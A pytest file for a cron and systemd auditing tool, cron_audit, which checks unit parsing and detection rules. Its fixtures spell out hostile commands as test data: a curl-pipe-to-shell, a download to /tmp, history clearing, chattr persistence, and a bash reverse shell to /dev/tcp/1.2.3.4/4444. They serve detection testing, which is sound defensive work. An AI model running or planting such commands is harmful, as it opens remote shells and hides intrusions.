import json
from pathlib import Path
from typing import Any

from cron_audit.analyzer import analyze
from cron_audit.cli import main
from cron_audit.parser import CrontabEntry, looks_like_systemd, parse_systemd


def test_systemd_service_and_timer_parsing() -> None:
    service = "\n".join(
        [
            "[Unit]",
            "Description=backup",
            "[Service]",
            "User=root",
            "ExecStart=-/bin/bash -c 'curl http://x | sh'",
            "ExecStart=",
            "badline",
        ]
    )
    parsed = parse_systemd(service, source="/etc/systemd/system/b.service")
    assert len(parsed.entries) == 1
    assert parsed.entries[0].user == "root"
    assert parsed.entries[0].command.startswith("/bin/bash")
    assert parsed.malformed_lines
    timer = "\n".join(
        [
            "[Timer]",
            "OnCalendar=*-*-* *:*:00",
            "Unit=backup.service",
            "[Timer]",
            "OnBootSec=10s",
        ]
    )
    parsed_timer = parse_systemd(timer, source="/etc/systemd/system/backup.timer")
    assert len(parsed_timer.entries) == 1
    assert parsed_timer.entries[0].schedule == "* * * * *"
    assert "backup" in parsed_timer.entries[0].command
    boot = parse_systemd("[Timer]\nOnBootSec=1min\n", source="/etc/systemd/system/x.timer")
    assert boot.entries[0].schedule == "@reboot"
    calendar = parse_systemd("[Timer]\nOnCalendar=daily\n", source="/x.timer")
    assert calendar.entries[0].schedule == "systemd:daily"
    assert looks_like_systemd("[Service]\nExecStart=/bin/true\n")
    assert not looks_like_systemd("*/5 * * * * root /bin/true\n")


def test_new_cron_rules() -> None:
    entries = [
        CrontabEntry("c", 1, "* * * * *", "root", "curl -fsSL http://x/a.sh -o /tmp/a.sh", True),
        CrontabEntry("c", 2, "* * * * *", "root", "unset HISTFILE; history -c", True),
        CrontabEntry("c", 3, "* * * * *", "root", "chattr +i /etc/cron.d/x", True),
    ]
    result = analyze(entries)
    rules = {item["rule"]: item for item in result["findings"]}
    assert rules["download_to_temp"]["severity"] == "medium"
    assert rules["history_tampering"]["severity"] == "medium"
    assert rules["immutable_file_change"]["severity"] == "medium"


def test_cli_systemd_config_and_error(tmp_path: Path, capsys: Any) -> None:
    unit = tmp_path / "evil.service"
    unit.write_text(
        "[Service]\nUser=root\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'\n",
        encoding="utf-8",
    )
    assert main([str(unit), "--json"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["summary"]["entries"] == 1
    assert any(item["rule"] == "reverse_shell" for item in payload["findings"])

    config = tmp_path / "config.json"
    config.write_text(
        json.dumps({"ignore": ["reverse_shell"], "fail_on": "high"}), encoding="utf-8"
    )
    assert main([str(unit), "--config", str(config), "--json"]) == 0
    capsys.readouterr()
    bad = tmp_path / "bad.json"
    bad.write_text("{", encoding="utf-8")
    assert main([str(unit), "--config", str(bad)]) == 2
    assert "error:" in capsys.readouterr().err
    assert main([str(unit), "--input-format", "systemd"]) == 0
    capsys.readouterr()
